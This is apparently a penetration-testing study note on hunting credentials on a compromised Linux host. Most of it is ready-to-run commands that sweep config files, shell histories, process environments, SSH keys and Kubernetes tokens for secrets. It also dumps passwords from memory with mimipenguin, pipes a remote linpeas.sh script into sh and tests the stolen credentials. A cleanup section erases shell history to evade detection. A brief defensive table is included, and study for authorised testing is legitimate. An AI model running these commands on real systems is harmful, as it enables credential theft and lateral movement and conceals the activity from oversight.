# 🐧 05_Linux_Credentials
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

> [!TLDR]
> **WHEN:** You have gained initial access to a Linux system and need to pivot, escalate, or move laterally.
>
> **FLOW:** ENUMERATE CONTEXT → SYSTEMATIC FILE SEARCH (`find`/`grep`) → ANALYZE HISTORY/ENV VARS → RUN AUTOMATED TOOLS (LinPEAS/LaZagne) → VALIDATE
>
> **PRIMARY CHECKS:** `~/.ssh/`, `/etc/*.conf`, `.*_history`, `/proc/*/environ`, `mimipenguin`, `linpeas.sh`
>
> **GOAL:** Uncover plaintext passwords, API keys, SSH private keys, and service account credentials hidden in configuration files, memory, or history to facilitate lateral movement or privilege escalation.

---

## 🎯 OBJECTIVE

Systematically search the Linux file system, process memory, and environment variables to extract stored credentials. Unlike Windows, Linux heavily relies on plaintext configuration files, shell histories, and environment variables, making methodical file hunting and process analysis highly effective for post-exploitation.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# LinPEAS (Comprehensive automated check)
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
# OR run specific password checks
./linpeas.sh -a | grep -i "password\|secret\|key"
```

## Manual

### Context & Environment Assessment
```bash
# Check current user context and privileges
id; groups; sudo -l

# Inspect environment variables for secrets
env | grep -iE "(password|secret|key|token|auth)"

# Check for SSH keys and configs
ls -la ~/.ssh/
cat ~/.ssh/config 2>/dev/null
```

> [!CHECK]  
> **Look for:**
> - World-readable configuration files in `/etc/` or `/opt/`.
> - Unusual files in `/tmp/` or user home directories (e.g., `notes.txt`, `backup.sql`).
> - Processes running as root or other users that might have credentials in their environment (`/proc/<PID>/environ`).

---

# 🧭 02 — DECISION TREE

```text
                     LINUX SYSTEM ACCESSED
                          │
                          ▼
                 Check High-Value Locations
                 (~/.ssh, ~/.bash_history, env)
                          │
                          ▼
                 Found Credentials?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Validate & Pivot  Run HTB Academy Systematic Search
                                (Extension/Content Loops)
                                      │
                                      ▼
                                Check Application Configs
                                (Web, DB, Systemd)
                                      │
                                      ▼
                                Run Automated Tools
                                (LinPEAS, LaZagne, Mimipenguin)
                                      │
                                      ▼
                                Check Containers/K8s
                                (If applicable)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — HTB Academy Systematic File Search

> [!WHEN]  
> You need a thorough, noise-reduced sweep of the filesystem for credential-bearing files without relying on external tools.

### EXPLOIT (File Extension Search)
```bash
# 1. Search for configuration files (.conf, .config, .cnf)
for l in $(echo ".conf .config .cnf"); do echo -e "\nFile extension: " $l; find / -name *$l 2>/dev/null | grep -v "lib\|fonts\|share\|core" ; done

# 2. Search specific config files for credentials
for i in $(find / -name *.cnf 2>/dev/null | grep -v "doc\|lib"); do echo -e "\nFile: " $i; grep "user\|password\|pass" $i 2>/dev/null | grep -v "\#"; done

# 3. Search for database files
for l in $(echo ".sql .db .*db .db*"); do echo -e "\nDB File extension: " $l; find / -name *$l 2>/dev/null | grep -v "doc\|lib\|headers\|share\|man"; done

# 4. Search for script files
for l in $(echo ".py .pyc .pl .go .jar .c .sh"); do echo -e "\nFile extension: " $l; find / -name *$l 2>/dev/null | grep -v "doc\|lib\|headers\|share"; done

# 5. Search for notes and text files (including files without extensions)
find /home/* -type f -name "*.txt" -o ! -name "*.*" 2>/dev/null
```

---

## Attack Vector 2 — History & Log Analysis

> [!WHEN]  
> Users or administrators have inadvertently typed passwords, connection strings, or sensitive commands into the terminal.

### EXPLOIT
```bash
# 1. Check bash/zsh history for all users
tail -n 20 /home/*/.bash_history /home/*/.zsh_history 2>/dev/null | grep -iE "(ssh|mysql|psql|password|passwd|sudo)"

# 2. Application-specific history
cat ~/.mysql_history ~/.psql_history ~/.python_history ~/.lesshst ~/.viminfo 2>/dev/null | grep -iE "(password|secret|key)"

# 3. Comprehensive log analysis for auth/credential events
for i in $(ls /var/log/* 2>/dev/null); do 
    GREP=$(grep -iE "accepted|session opened|session closed|failure|failed|ssh|password changed|new user|delete user|sudo|COMMAND=|logs" $i 2>/dev/null)
    if [[ $GREP ]]; then echo -e "\n#### Log file: " $i; echo "$GREP"; fi
done
```

---

## Attack Vector 3 — Process & Memory Extraction

> [!WHEN]  
> Credentials are not on disk but are held in the memory of running services (e.g., databases, web servers, SSH agents).

### EXPLOIT
```bash
# 1. Extract environment variables from all running processes
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -iE "(password|secret|key|token)"

# 2. Mimipenguin (Requires root/sudo)
wget https://raw.githubusercontent.com/huntergregal/mimipenguin/master/mimipenguin.py
chmod +x mimipenguin.py
sudo python3 mimipenguin.py

# 3. Manual Process Memory Dump (if gcore is available)
gcore <PID>
strings core.<PID> | grep -iE "(password|secret|key|token)"
```

---

## Attack Vector 4 — Container & Orchestration Secrets

> [!WHEN]  
> The Linux host is running Docker or Kubernetes, which often store secrets in predictable locations.

### EXPLOIT
```bash
# Docker
cat ~/.docker/config.json
find / -name "docker-compose.yml" -o -name ".env" -path "*/docker/*" 2>/dev/null

# Kubernetes (if kubectl is available or inside a pod)
cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null
cat ~/.kube/config 2>/dev/null
```

---

# 🧪 04 — VERIFICATION

After discovering potential credentials:

```bash
# 1. Test SSH Key
chmod 600 discovered_id_rsa
ssh -i discovered_id_rsa user@target_ip

# 2. Test Database Connection
mysql -u discovered_user -p'discovered_password' -h 127.0.0.1

# 3. Test Sudo Privileges
sudo -l  # (If password was found for current user)
```

> [!SUCCESS]  
> The extracted credential grants access to a new user account, elevated privileges, or a secondary internal system.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Aggressive `find` and `grep` commands can generate high CPU load and trigger IDS/EDR alerts. Leave no trace of your hunting activities.

### Action
```bash
# 1. Clear command history
history -c
unset HISTFILE

# 2. Remove downloaded tools and temporary files
rm -f /tmp/linpeas.sh /tmp/mimipenguin.py /tmp/core.*

# 3. Unset any environment variables you may have created
unset PASSWORD SECRET_KEY
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LINUX CREDENTIAL HUNTING
│
├── 1. Quick Wins: `env`, `~/.ssh/`, `.*_history`, `sudo -l`
├── 2. HTB Academy Loops: Systematic `find`/`grep` by extension
├── 3. Process Memory: `/proc/*/environ`, `mimipenguin`
├── 4. App Specific: `/var/www/`, `/etc/mysql/`, `/etc/systemd/`
├── 5. Containers: `~/.docker/config.json`, K8s service accounts
└── 6. Validate: Test SSH, DB, or sudo immediately
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| HTB Config Search | `for l in $(echo ".conf .config .cnf"); do find / -name *$l 2>/dev/null \| grep -v "lib\|share"; done` |
| HTB Content Grep | `for i in $(find / -name *.cnf 2>/dev/null); do grep "user\|password" $i 2>/dev/null \| grep -v "\#"; done` |
| Find SSH Keys | `find / -name "id_*" -type f 2>/dev/null \| grep -v ".pub"` |
| Process Envs | `cat /proc/*/environ 2>/dev/null \| tr '\0' '\n' \| grep -iE "pass\|secret\|key"` |
| Mimipenguin | `sudo python3 mimipenguin.py` |
| Firefox Decrypt | `python3 firefox_decrypt.py ~/.mozilla/firefox/*.default` |
| Docker Secrets | `cat ~/.docker/config.json` |
| Clear History | `history -c && unset HISTFILE` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| File System Sweeps | High volume of `find`/`grep` processes; auditd alerts on `/etc/` reads | Restrict read access to config files; implement File Integrity Monitoring (FIM). |
| History Extraction | Unusual reads of `.*_history` files by non-owners | Configure `HISTCONTROL=ignorespace` and regularly clear history; use `PROMPT_COMMAND` to log to a central server. |
| Memory Dumping | `gcore`, `ptrace`, or `mimipenguin` execution | Enable Yama ptrace scope (`kernel.yama.ptrace_scope=1`); deploy EDR to block unauthorized memory reads. |
| Env Var Leaks | World-readable `/proc/<PID>/environ` | Ensure services drop privileges and run with minimal environment variables; restrict `/proc` mounting. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **In Linux, the file system is the ultimate source of truth.** While Windows relies heavily on the registry and LSASS, Linux administrators frequently leave plaintext credentials in `.conf` files, `.env` files, and shell histories. The HTB Academy systematic `for` loops are invaluable because they filter out the noise of `/lib` and `/share` directories, focusing purely on high-yield configuration and script files. Always check `/proc/*/environ`—it’s a goldmine for modern containerized and systemd applications.

> [!TLDR]  
> **1. Check Env/History/SSH → 2. Run HTB Academy `find`/`grep` loops → 3. Check `/proc/*/environ` → 4. Run Mimipenguin/LinPEAS → 5. Validate & Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

